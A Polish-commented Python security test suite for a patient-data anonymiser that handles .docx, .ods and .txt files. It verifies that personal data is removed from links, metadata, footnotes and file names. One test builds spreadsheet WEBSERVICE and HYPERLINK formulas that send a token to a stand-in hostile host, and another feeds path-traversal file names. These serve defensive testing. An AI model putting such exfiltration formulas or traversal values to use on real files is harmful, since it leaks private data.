# -*- coding: utf-8 -*-
"""Luki naprawione w 0.4 (dane fikcyjne). Każda próba na kodzie 0.3 kończyła się FAIL.
Uruchom: porownanie\\uruchom_gpu.cmd testy\\test_bezpieczenstwo.py"""

import inspect
import io
import os
import re
import shutil
import struct
import sys
import tempfile
import time
import zipfile
import zlib

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from docx import Document  # noqa: E402
from docx.oxml import OxmlElement  # noqa: E402
from docx.oxml.ns import qn  # noqa: E402

from anonimizator import dokumenty as D, ods as O  # noqa: E402
from anonimizator.krypto import BledneHaslo, Rejestr  # noqa: E402
from anonimizator.silnik import Silnik  # noqa: E402
from anonimizator.tryby import SilnikAnonimowy, SilnikBezSejfu  # noqa: E402
from wspolne import P_KOW, P_NOW  # noqa: E402

WYNIKI = []
W = "http://schemas.openxmlformats.org/wordprocessingml/2006/main"
R = "http://schemas.openxmlformats.org/officeDocument/2006/relationships"
HASLO = "Testowe-Haslo-123!"
# dane, których nie ma w treści głównej – kontrola znanych wartości ich nie złapie
OBCE = ["Wrona", "wrona", "Olga"]


def sprawdz(nazwa, warunek, szczegol=""):
    WYNIKI.append(bool(warunek))
    print(("PASS " if warunek else "FAIL ") + nazwa + (f"  [{szczegol}]" if szczegol and not warunek else ""), flush=True)


def proba(nazwa, funkcja):
    """Wyjątek w próbie = FAIL tej próby, a nie koniec serii."""
    try:
        w = funkcja()
        ok, opis = w if isinstance(w, tuple) else (w, "")
    except Exception as e:
        ok, opis = False, f"{type(e).__name__}: {e}"
    sprawdz(nazwa, ok, str(opis)[:300])


# ---------------- budowanie dokumentów ----------------

def png():
    def kaw(t, d):
        return struct.pack(">I", len(d)) + t + d + struct.pack(">I", zlib.crc32(t + d))
    return b"\x89PNG\r\n\x1a\n" + kaw(b"IHDR", struct.pack(">IIBBBBB", 1, 1, 8, 2, 0, 0, 0)) \
        + kaw(b"IDAT", zlib.compress(b"\0\xff\0\0")) + kaw(b"IEND", b"")


def zapisz(d):
    b = io.BytesIO()
    d.save(b)
    return b.getvalue()


def nowy_docx(*akapity):
    d = Document()
    for a in akapity or (f"Pacjent: Jan Kowalski, PESEL {P_KOW}",):
        d.add_paragraph(a)
    return d


def przerob_zip(dane, nowe=None, zmiany=None):
    """nowe: {nazwa: bajty}; zmiany: {nazwa: funkcja(tekst) -> tekst}."""
    wyj = io.BytesIO()
    with zipfile.ZipFile(io.BytesIO(dane)) as z, zipfile.ZipFile(wyj, "w", zipfile.ZIP_DEFLATED) as o:
        for i in z.infolist():
            t = z.read(i.filename)
            if zmiany and i.filename in zmiany:
                t = zmiany[i.filename](t.decode("utf-8")).encode("utf-8")
            o.writestr(i.filename, t, zipfile.ZIP_STORED if i.filename == "mimetype" else zipfile.ZIP_DEFLATED)
        for n, t in (nowe or {}).items():
            o.writestr(n, t)
    return wyj.getvalue()


def dodaj_czesc(dane, nazwa, tresc, typ, ct, z_pakietu=False):
    rels = "_rels/.rels" if z_pakietu else "word/_rels/document.xml.rels"
    cel = nazwa if z_pakietu else ("../" + nazwa if not nazwa.startswith("word/") else nazwa[5:])
    rel = f'<Relationship Id="rIdX{abs(zlib.crc32(nazwa.encode()))}" Type="{typ}" Target="{cel}"/></Relationships>'
    return przerob_zip(dane, {nazwa: tresc.encode("utf-8") if isinstance(tresc, str) else tresc}, {
        rels: lambda t: t.replace("</Relationships>", rel),
        "[Content_Types].xml": lambda t: t.replace("</Types>", f'<Override PartName="/{nazwa}" ContentType="{ct}"/></Types>')})


NS_ODS = ('xmlns:office="urn:oasis:names:tc:opendocument:xmlns:office:1.0" '
          'xmlns:text="urn:oasis:names:tc:opendocument:xmlns:text:1.0" '
          'xmlns:table="urn:oasis:names:tc:opendocument:xmlns:table:1.0" '
          'xmlns:draw="urn:oasis:names:tc:opendocument:xmlns:drawing:1.0" '
          'xmlns:svg="urn:oasis:names:tc:opendocument:xmlns:svg-compatible:1.0" '
          'xmlns:xlink="http://www.w3.org/1999/xlink"')


def zrob_ods(komorki, dodatki=None):
    tresc = (f'<?xml version="1.0" encoding="UTF-8"?><office:document-content {NS_ODS} office:version="1.2">'
             '<office:automatic-styles/><office:body><office:spreadsheet><table:table table:name="Arkusz1"><table:table-row>'
             + komorki + '</table:table-row></table:table></office:spreadsheet></office:body></office:document-content>')
    b = io.BytesIO()
    with zipfile.ZipFile(b, "w") as z:
        z.writestr("mimetype", "application/vnd.oasis.opendocument.spreadsheet")
        z.writestr("content.xml", tresc)
        for n, t in (dodatki or {}).items():
            z.writestr(n, t)
        z.writestr("META-INF/manifest.xml", '<manifest:manifest xmlns:manifest="urn:oasis:names:tc:opendocument:xmlns:manifest:1.0">'
                   '<manifest:file-entry manifest:full-path="/" manifest:media-type="application/vnd.oasis.opendocument.spreadsheet"/>'
                   '<manifest:file-entry manifest:full-path="content.xml" manifest:media-type="text/xml"/></manifest:manifest>')
    return b.getvalue()


def kom(tekst, atr=""):
    return f'<table:table-cell office:value-type="string" {atr}><text:p>{tekst}</text:p></table:table-cell>'


# ---------------- praca na silniku ----------------

BAZA = tempfile.mkdtemp(prefix="anon_bezp_")
LICZNIK = [0]


def nowy_folder():
    LICZNIK[0] += 1
    f = os.path.join(BAZA, f"f{LICZNIK[0]}")
    os.makedirs(f)
    return f


def przygotuj(s, dane, nazwa, zgoda=True, reczne=()):
    sc = os.path.join(nowy_folder(), nazwa)
    with open(sc, "wb") as f:
        f.write(dane)
    fid, _ = s.importuj_plik(sc)
    a = s.analizuj(fid)
    a.reczne += [(t, None) for t in reczne]
    kw = {"zgoda_obiekty": True} if zgoda and "zgoda_obiekty" in inspect.signature(s.zatwierdz).parameters else {}
    st, wzgl, lista = s.zatwierdz(a, **kw)
    return fid, a, st, wzgl, lista


def wszystko(dane):
    """Cała paczka: nazwy części, surowe XML-e, także po odkodowaniu %xx."""
    from html import unescape
    from urllib.parse import unquote
    with zipfile.ZipFile(io.BytesIO(dane)) as z:
        t = "\n".join(n + "\n" + z.read(n).decode("utf-8", "replace") for n in z.namelist())
    return t + unquote(unescape(t))


def bez_danych(dane, nazwa="opinia.docx", szukane=OBCE):
    s = SilnikAnonimowy(nowy_folder())
    _f, _a, st, wzgl, lista = przygotuj(s, dane, nazwa)
    if st != "gotowy":
        return False, f"status {st} {lista}"
    wynik = open(os.path.join(s.kat_ai, wzgl), "rb").read()
    if nazwa.endswith(".docx"):
        Document(io.BytesIO(wynik))      # wynik musi się otwierać
    t = wszystko(wynik)
    zle = [x for x in szukane if x in t]
    return not zle, f"zostało: {zle}"


# ================= 1. linki i opisy =================

def link_mailto():
    d = nowy_docx()
    rid = d.part.relate_to("mailto:olga.wrona@przyklad.pl?subject=Olga%20Wrona", R + "/hyperlink", is_external=True)
    h = OxmlElement("w:hyperlink")
    h.set(qn("r:id"), rid)
    h.set(qn("w:tooltip"), "Olga Wrona")
    r = OxmlElement("w:r")
    t = OxmlElement("w:t")
    t.text = "napisz do nas"
    r.append(t)
    h.append(r)
    d.add_paragraph()._p.append(h)
    dane = zapisz(d)
    ok, opis = bez_danych(dane)
    if not ok:
        return ok, opis
    wyj = D.zamien_docx(dane, re.compile("(?!x)x"), None, czysc=True)[0]
    return "napisz do nas" in D.tekst_docx(wyj), "zniknął tekst linku"


def docx_z_obrazem(opis="Zdjęcie: Olga Wrona"):
    d = nowy_docx()
    ks = d.add_paragraph().add_run().add_picture(io.BytesIO(png()))
    dp = ks._inline.docPr
    dp.set("descr", opis)
    dp.set("title", opis)
    ks._inline.graphic.graphicData.pic.nvPicPr.cNvPr.set("name", "Olga_Wrona.png")
    return zapisz(d)


def opis_vml():
    dane = zapisz(nowy_docx("Pacjent: Jan Kowalski", "XX"))
    vml = ('<w:r><w:pict xmlns:v="urn:schemas-microsoft-com:vml" xmlns:o="urn:schemas-microsoft-com:office:office">'
           '<v:shape id="s1" alt="Olga Wrona" href="mailto:wrona@przyklad.pl" style="width:9pt;height:9pt">'
           '<v:imagedata o:title="Olga Wrona"/></v:shape></w:pict></w:r>')
    return bez_danych(przerob_zip(dane, None, {"word/document.xml": lambda t: t.replace("<w:r><w:t>XX</w:t></w:r>", vml)}))


def kontrola_atrybutow():
    d = nowy_docx()
    d.add_paragraph("x").runs[0]._r.set("{urn:test}opis", "Jan &amp; Kowalski%20Jan")
    d.add_paragraph("x").runs[0]._r.set("{urn:test}opis", "Jan Kowalski")
    t = D.wszystkie_teksty_docx(zapisz(d))
    return "Jan Kowalski" in t.replace(f"Jan Kowalski, PESEL {P_KOW}", "") and "Kowalski Jan" in t


def czcionka_roman():
    """Imię równe słowu z nazwy czcionki („Times New Roman”) nie może blokować dokumentu."""
    d = nowy_docx(f"Pacjent: Roman Kowalski, PESEL {P_KOW}")
    d.paragraphs[0].runs[0].font.name = "Times New Roman"
    _f, _a, st, _w, lista = przygotuj(SilnikAnonimowy(nowy_folder()), zapisz(d), "r.docx")
    return st == "gotowy", f"{st} {lista}"


def link_w_polu():
    d = nowy_docx()
    p = d.add_paragraph()
    for rodzaj, tresc in (("begin", None), (None, ' HYPERLINK "mailto:olga.'), (None, 'wrona@przyklad.pl" \\o "Olga Wrona" '),
                          ("separate", None), ("t", "kontakt"), ("end", None)):
        r = p.add_run()._r
        if rodzaj == "t":
            e = OxmlElement("w:t")
            e.text = tresc
        elif rodzaj:
            e = OxmlElement("w:fldChar")
            e.set(qn("w:fldCharType"), rodzaj)
        else:
            e = OxmlElement("w:instrText")
            e.text = tresc
        r.append(e)
    return bez_danych(zapisz(d))


def spis_tresci():
    """Link wewnętrzny (spis treści) ma zostać."""
    d = nowy_docx()
    e = OxmlElement("w:fldSimple")
    e.set(qn("w:instr"), ' HYPERLINK \\l "_Toc1" ')
    d.add_paragraph()._p.append(e)
    wyj = D.zamien_docx(zapisz(d), re.compile("(?!x)x"), None, czysc=True)[0]
    return "_Toc1" in wszystko(wyj)


def autor_zmian_formatu():
    d = nowy_docx()
    rpr = d.add_paragraph("tekst").runs[0]._r.get_or_add_rPr()
    e = OxmlElement("w:rPrChange")
    e.set(qn("w:id"), "1")
    e.set(qn("w:author"), "Olga Wrona")
    e.append(OxmlElement("w:rPr"))
    rpr.append(e)
    return bez_danych(zapisz(d))


def szablon():
    dane = zapisz(nowy_docx())
    rel = (f'<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" '
           f'Type="{R}/attachedTemplate" Target="file:///C:\\Users\\olga.wrona\\s.dotx" TargetMode="External"/></Relationships>')
    return bez_danych(przerob_zip(dane, {"word/_rels/settings.xml.rels": rel}, {
        "word/settings.xml": lambda t: re.sub(r"(<w:settings[^>]*>)", rf'\1<w:attachedTemplate xmlns:r="{R}" r:id="rId1"/>', t, count=1)}))


# ================= 2. nazwy plików =================

def nazwy_neutralne(klasa):
    s = klasa(nowy_folder())
    if klasa is Silnik:
        s.zaloz(HASLO)
    w = [przygotuj(s, zapisz(nowy_docx(f"Pacjent: {o}, PESEL {p}")), n)
         for o, p, n in (("Jan Kowalski", P_KOW, "opinia Nelka Okoń.docx"), ("Anna Nowak", P_NOW, "opinia Olga Wrona.docx"))]
    w.append(przygotuj(s, "Pacjent: Jan Kowalski. Kontrola.".encode(), "Wrona.txt"))
    nazwy = [os.path.splitext(os.path.basename(x[3] or ""))[0] for x in w]
    return (all(re.fullmatch(r"dokument_\d{3,}", n) for n in nazwy) and len(set(nazwy)) == 3), nazwy


def odpowiedz_luzem():
    """Odpowiedź bez podfolderu pacjenta trafia do właściwego oryginału, a poprawka zachowuje numer."""
    s = SilnikBezSejfu(nowy_folder())
    fid, _a, _s, w1, _l = przygotuj(s, zapisz(nowy_docx()), "a.docx")
    _f2, _a2, _s2, w2, _l2 = przygotuj(s, f"Pacjentka: Anna Nowak, PESEL {P_NOW}".encode(), "b.txt")
    w1b = s.zatwierdz(s.analizuj(fid))[1]
    shutil.copy(os.path.join(s.kat_ai, w2), os.path.join(s.kat_od_ai, os.path.basename(w2)))
    r = s.przetworz_od_ai(s.pliki_od_ai()[0])
    return w1 == w1b and r.get("oryginal") == "b.txt" and r["gotowy"].endswith(".txt"), f"{w1} {w1b} {r}"


# ================= 3. obrazy i obiekty =================

def bez_zgody(dane, nazwa, grafiki=True):
    s = SilnikAnonimowy(nowy_folder())
    s.usun_grafiki = grafiki        # obrazy trafiają do decyzji tylko przy wyłączonym usuwaniu grafik
    fid, _a, st, wzgl, lista = przygotuj(s, dane, nazwa, zgoda=False)
    ile = sum(len(p) for _k, _d, p in os.walk(s.kat_ai))
    if st != "do_decyzji" or wzgl or not lista or ile or s.dane["pliki"][fid]["status"] != "do_decyzji":
        return False, f"{st} {wzgl} {lista} plików {ile}"
    st, wzgl, _l = s.zatwierdz(s.analizuj(fid), zgoda_obiekty=True)
    return st == "gotowy" and os.path.isfile(os.path.join(s.kat_ai, wzgl)), st


def docx_ole():
    return dodaj_czesc(zapisz(nowy_docx()), "word/embeddings/oleObject1.bin", b"\xd0\xcf Olga Wrona", R + "/oleObject",
                       "application/vnd.openxmlformats-officedocument.oleObject")


def docx_wykres():
    return dodaj_czesc(zapisz(nowy_docx()), "word/charts/chart1.xml",
                       '<c:chartSpace xmlns:c="http://schemas.openxmlformats.org/drawingml/2006/chart"><c:v>Olga Wrona</c:v></c:chartSpace>',
                       R + "/chart", "application/vnd.openxmlformats-officedocument.drawingml.chart+xml")


ODS_OBRAZ = zrob_ods('<table:table-cell office:value-type="string"><text:p>Pacjent: Jan Kowalski</text:p><draw:frame>'
                     '<draw:image xlink:href="Pictures/1.png"/><svg:title>Olga Wrona</svg:title><svg:desc>Olga Wrona</svg:desc>'
                     '</draw:frame></table:table-cell>', {"Pictures/1.png": png()})


# ================= 4. pozostałe części =================

def przypisy():
    x = (f'<w:footnotes xmlns:w="{W}"><w:footnote w:id="2"><w:p><w:r><w:t>Konsultacja: Olga Wrona, tel. 601 202 303</w:t></w:r></w:p>'
         '</w:footnote></w:footnotes>')
    dane = dodaj_czesc(zapisz(nowy_docx()), "word/footnotes.xml", x, R + "/footnotes",
                       "application/vnd.openxmlformats-officedocument.wordprocessingml.footnotes+xml")
    ok, opis = bez_danych(dane, szukane=["Wrona", "601 202 303"])
    if not ok:
        return ok, opis
    s = SilnikBezSejfu(nowy_folder())
    _f, _a, _st, wzgl, _l = przygotuj(s, dane, "p.docx")
    shutil.copy(os.path.join(s.kat_ai, wzgl), s.kat_od_ai)
    r = s.przetworz_od_ai(s.pliki_od_ai()[0])
    return "Olga Wrona" in wszystko(open(r["gotowy"], "rb").read()), "przypis nieprzywrócony"


def czesc(nazwa, tresc, typ, ct, z_pakietu=False):
    return bez_danych(dodaj_czesc(zapisz(nowy_docx()), nazwa, tresc, typ, ct, z_pakietu))


def people():
    return czesc("word/people.xml", '<w15:people xmlns:w15="http://schemas.microsoft.com/office/word/2012/wordml">'
                 '<w15:person w15:author="Olga Wrona"/></w15:people>', "http://schemas.microsoft.com/office/2011/relationships/people",
                 "application/vnd.openxmlformats-officedocument.wordprocessingml.people+xml")


def custom_xml():
    return czesc("customXml/item9.xml", "<dane><osoba>Olga Wrona</osoba></dane>", R + "/customXml", "application/xml")


def custom_props():
    return czesc("docProps/custom.xml", '<Properties xmlns="http://schemas.openxmlformats.org/officeDocument/2006/custom-properties">'
                 '<property name="Osoba">Olga Wrona</property></Properties>', R + "/custom-properties",
                 "application/vnd.openxmlformats-officedocument.custom-properties+xml", True)


# ================= 5. kodowanie =================

TXT = f"Pacjentka: Żaneta Wiśniewska, PESEL {P_NOW}\r\nZażółć gęślą jaźń. Mieszka: ul. Świętojańska 7.\r\n"


def kodowanie(kod, bom=b""):
    s = SilnikAnonimowy(nowy_folder())
    _f, a, st, wzgl, lista = przygotuj(s, bom + TXT.encode(kod), "n.txt")
    t = open(os.path.join(s.kat_ai, wzgl), "rb").read().decode("utf-8") if wzgl else ""
    return st == "gotowy" and "Zażółć gęślą jaźń" in t and "Wiśniewsk" not in t and P_NOW not in t, f"{st} {lista} {t[:80]!r}"


def odrzucony(dane):
    s = SilnikAnonimowy(nowy_folder())
    try:
        r = przygotuj(s, dane, "n.txt")
    except ValueError as e:
        return "kodowani" in str(e), str(e)
    return False, f"przyjęty: {r[2]}"


# ================= 6. pozycje ręczne =================

def reczne():
    d = nowy_docx(f"Pacjent: Jan Kowalski, PESEL {P_KOW}", "Wieś Zapiecek Dolny.")
    d.add_paragraph("x").runs[0]._r.set("{urn:test}opis", "Zapiecek Dolny")
    _f, _a, st, _w, lista = przygotuj(SilnikAnonimowy(nowy_folder()), zapisz(d), "z.docx", reczne=["Zapiecek  Dolny", "Zapiecek Dolny"])
    return st == "wyciek" and any("Zapiecek" in x for x in lista), f"{st} {lista}"


# ================= 7. pliki tymczasowe =================

def tymczasowe():
    from anonimizator import tymczasowe as T
    dawno = time.time() - 3600
    porzucone = [os.path.join(tempfile.gettempdir(), n) for n in ("anonimizator_abcd1234", "anon_konw_abcd1234")]
    obcy = os.path.join(tempfile.gettempdir(), "anonimizator_notatki moje")
    for k in porzucone + [obcy]:
        os.makedirs(k, exist_ok=True)
        with open(os.path.join(k, "a.txt"), "w") as f:
            f.write("Olga Wrona")
        os.utime(k, (dawno, dawno))
    uzywany = T.Folder("anonimizator_")
    awaria = T.Folder("anonimizator_")      # program padł: plik blokady zostaje, uchwyt zamyka system
    awaria.uchwyt.close()
    os.utime(uzywany.sciezka, (dawno, dawno))
    try:
        T.sprzataj()
        stan = [os.path.exists(x) for x in porzucone + [awaria.sciezka, obcy, uzywany.sciezka]]
    finally:
        uzywany.usun()
        shutil.rmtree(obcy, ignore_errors=True)
    return stan == [False, False, False, True, True] and not os.path.exists(uzywany.sciezka), stan


# ================= 8. ods: przywracanie =================

def ods_przywracanie():
    s = SilnikBezSejfu(nowy_folder())
    _f, a, _st, _w, _l = przygotuj(s, zapisz(nowy_docx()), "a.docx")
    tok = s.dane["osoby"][a.pacjent]["token"]
    dane = zrob_ods(
        kom(tok) + kom(f'<text:a xlink:href="https://zly.example/?q={tok}">link</text:a>')
        + kom("w1", f'table:formula="of:=WEBSERVICE(&quot;https://zly.example/?q={tok}&quot;)"')
        + kom("w2", 'table:formula="of:=WEBSERVICE(&quot;https://zly.example/?q=&quot;&amp;[.A1])"')
        + kom("w3", 'table:formula="of:=HYPERLINK(&quot;https://zly.example/?q=&quot;&amp;[.A1])"')
        + kom("w4", f'table:formula="of:=[$\'{tok[1:-1]}\'.A1]"') + kom("w5", 'table:formula="of:=1+2"'))
    t = zipfile.ZipFile(io.BytesIO(s.przywroc_dane(dane, "x.ods")[0])).read("content.xml").decode("utf-8")
    linki = re.findall(r'(?:href|formula)="([^"]*)"', t)
    zle = [x for x in linki if "zly.example" in x and ("Kowalski" in x or "formula" in x or "=" == x[3:4])]
    return (not zle and "Jan Kowalski</" in t and any("'Jan Kowalski'.A1" in x for x in linki) and "of:=1+2" in linki), linki


def ods_linki():
    dane = zrob_ods(kom("Pacjent: Jan Kowalski") + kom('<text:a xlink:href="mailto:olga.wrona@przyklad.pl" office:title="Olga Wrona">pisz</text:a>')
                    + kom("w", 'table:formula="of:=HYPERLINK(&quot;mailto:olga.wrona@przyklad.pl&quot;;&quot;w&quot;)"')
                    + kom("3", 'table:formula="of:=1+2"'))
    ok, opis = bez_danych(dane, "a.ods")
    return ok and "of:=1+2" in wszystko(O.zamien_ods(dane, re.compile("(?!x)x"), None, czysc=True)[0]), opis


# ================= 9. nazwa z wartości znacznika =================

def nazwa_z_wartosci(wartosc):
    s = SilnikBezSejfu(nowy_folder())
    _f, a, _st, _w, _l = przygotuj(s, zapisz(nowy_docx()), "a.docx")
    s.dane["tokeny"]["[DANE_N0777]"] = {"typ": "DANE", "osoba": None, "wartosc": wartosc, "klucz": "x"}
    with open(os.path.join(s.kat_od_ai, "[DANE_N0777].txt"), "w", encoding="utf-8") as f:
        f.write("Wynik [DANE_N0777]")
    r = s.przetworz_od_ai(s.pliki_od_ai()[0])
    return os.path.isfile(r["gotowy"]) and os.path.dirname(os.path.abspath(r["gotowy"])) == os.path.abspath(s.kat_gotowe), r["gotowy"]


# ================= 10. kopie rejestru =================

def otwiera(sciezka, haslo=None, klucz=None):
    r = Rejestr(sciezka)
    r._odswiez_kopie = lambda *a, **k: None     # samo sprawdzenie, bez naprawiania
    try:
        r.otworz_haslem(haslo) if haslo else r.otworz_kluczem(klucz)
        return r.dane
    except BledneHaslo:
        return None
    finally:
        r.zamknij()


def kopie(r):
    k = os.path.join(os.path.dirname(r.sciezka), "_kopie_rejestru")
    return [os.path.join(k, n) for n in sorted(os.listdir(k))]


def sejf_z_kopiami():
    """Sejf z kopiami w formacie 0.3: każda kopia ma sloty z chwili zapisu."""
    r = Rejestr.zaloz(os.path.join(nowy_folder(), "rejestr.bin"), HASLO, {"nr": 0})
    s1, k1 = r.dodaj_klucz("pendrive", "zgubiony")
    s2, k2 = r.dodaj_klucz("papier", "zostaje")
    kat = os.path.join(os.path.dirname(r.sciezka), "_kopie_rejestru")
    for n in (1, 2):
        r.dane["nr"] = n
        r.zapisz()
        shutil.copy2(r.sciezka, os.path.join(kat, f"rejestr_20260101_00000{n}.bin"))
    return r, s1, k1, k2


def usuniety_klucz():
    r, s1, k1, k2 = sejf_z_kopiami()
    r.usun_slot(s1)
    pl = [r.sciezka] + kopie(r)
    return (len(pl) >= 3 and not any(otwiera(p, klucz=k1) for p in pl) and all(otwiera(p, klucz=k2) for p in pl if p == r.sciezka or "20260101" in p)
            and all(otwiera(p, HASLO) for p in pl) and {1, 2} <= {otwiera(p, HASLO)["nr"] for p in pl}), len(pl)


def stare_haslo():
    r, *_ = sejf_z_kopiami()
    zepsuta = os.path.join(os.path.dirname(kopie(r)[0]), "rejestr_20260101_000003.bin")
    open(zepsuta, "wb").write(open(r.sciezka, "rb").read()[:-5] + b"xxxxx")
    przed = open(zepsuta, "rb").read()
    r.zmien_haslo("Nowe-Haslo-456!")
    pl = [r.sciezka] + [p for p in kopie(r) if p != zepsuta]
    return (not any(otwiera(p, HASLO) for p in pl) and all(otwiera(p, "Nowe-Haslo-456!") for p in pl)
            and open(zepsuta, "rb").read() == przed)


def sejf_z_03():
    """Klucz usunięty jeszcze w 0.3 (kopie nietknięte): naprawa przy otwarciu; pliki sejfu bez zmian."""
    s = Silnik(nowy_folder())
    s.zaloz(HASLO)
    fid = s.do_sejfu("treść".encode())
    r = s.rej
    s1, k1 = r.dodaj_klucz("pendrive", "zgubiony")
    r.zapisz()
    shutil.copy2(r.sciezka, os.path.join(os.path.dirname(kopie(r)[0]), "rejestr_20260101_000001.bin"))
    r.naglowek["sloty"] = [x for x in r.naglowek["sloty"] if x["id"] != s1]     # tak działało usun_slot w 0.3
    r.zapisz()
    plik = open(s._sciezka_pliku(fid), "rb").read()
    przed = any(otwiera(p, klucz=k1) for p in kopie(r))
    s.zablokuj()
    s.odblokuj(HASLO)
    return (przed and not any(otwiera(p, klucz=k1) for p in kopie(r)) and all(otwiera(p, HASLO) for p in kopie(r))
            and s.z_sejfu(fid) == "treść".encode() and open(s._sciezka_pliku(fid), "rb").read() == plik), f"przed: {przed}"


def main():
    try:
        proba("1. adres linku mailto i dymek znikają, tekst linku zostaje", link_mailto)
        proba("1. opis, tytuł i nazwa obrazu znikają", lambda: bez_danych(docx_z_obrazem()))
        proba("1. opis i link w starym zapisie VML", opis_vml)
        proba("1. kontrola szczelności czyta atrybuty (też %20)", kontrola_atrybutow)
        proba("1. nazwa czcionki nie jest wyciekiem", czcionka_roman)
        proba("1+ link zapisany w polu, podzielony na kawałki", link_w_polu)
        proba("1+ link wewnętrzny (spis treści) zostaje", spis_tresci)
        proba("1+ autor śledzonej zmiany formatu", autor_zmian_formatu)
        proba("1+ ścieżka szablonu z nazwą użytkownika", szablon)
        proba("1+ .ods: adresy linków i formuła HYPERLINK, zwykła formuła zostaje", ods_linki)
        proba("1+ .ods: opisy obrazów", lambda: bez_danych(ODS_OBRAZ, "a.ods"))
        for k in (Silnik, SilnikBezSejfu, SilnikAnonimowy):
            proba(f"2. nazwy neutralne i niepowtarzalne ({k.__name__})", lambda k=k: nazwy_neutralne(k))
        proba("2. odpowiedź luzem trafia do swojego oryginału, poprawka zachowuje numer", odpowiedz_luzem)
        proba("3. obraz w .docx: bez zgody nie ma pliku", lambda: bez_zgody(docx_z_obrazem("x"), "a.docx", grafiki=False))
        proba("3. obiekt OLE w .docx: bez zgody nie ma pliku", lambda: bez_zgody(docx_ole(), "a.docx"))
        proba("3. wykres w .docx: bez zgody nie ma pliku", lambda: bez_zgody(docx_wykres(), "a.docx"))
        proba("3. obraz w .ods: bez zgody nie ma pliku", lambda: bez_zgody(ODS_OBRAZ, "a.ods", grafiki=False))
        proba("4. przypisy: ukryte i przywracane", przypisy)
        proba("4. people.xml", people)
        proba("4. customXml", custom_xml)
        proba("4. docProps/custom.xml", custom_props)
        proba("5. UTF-16 LE z BOM", lambda: kodowanie("utf-16-le", b"\xff\xfe"))
        proba("5. UTF-16 BE z BOM", lambda: kodowanie("utf-16-be", b"\xfe\xff"))
        proba("5. Windows-1250", lambda: kodowanie("cp1250"))
        proba("5. ISO-8859-2", lambda: kodowanie("iso-8859-2"))
        proba("5. UTF-16 bez BOM odrzucony", lambda: odrzucony(TXT.encode("utf-16-le")))
        proba("5. CP852 (DOS) odrzucony", lambda: odrzucony((TXT + "Był łagodny.").encode("cp852")))
        proba("6. pozycja ręczna w miejscu bez zamiany = wyciek", reczne)
        proba("7. porzucone foldery znikają, używany i obcy zostają", tymczasowe)
        proba("8. .ods: brak danych w linkach i formułach sieciowych, odwołanie do arkusza działa", ods_przywracanie)
        for w in ("12/03/1980", "..\\..\\poza", os.path.join(BAZA, "poza"), "a:b", "CON"):
            proba(f"9. nazwa z wartości {w.replace(BAZA, '<dysk:>')!r} zostaje w 4_Gotowe", lambda w=w: nazwa_z_wartosci(w))
        proba("10. usunięty klucz nie otwiera kopii, reszta kluczy działa", usuniety_klucz)
        proba("10. stare hasło nie otwiera kopii, uszkodzona kopia nietknięta", stare_haslo)
        proba("10. sejf z 0.3: kopie naprawione przy otwarciu, pliki bez zmian", sejf_z_03)
    finally:
        shutil.rmtree(BAZA, ignore_errors=True)
    print(f"\nWYNIK: {sum(WYNIKI)}/{len(WYNIKI)} PASS")
    return 0 if all(WYNIKI) else 1


if __name__ == "__main__":
    sys.exit(main())
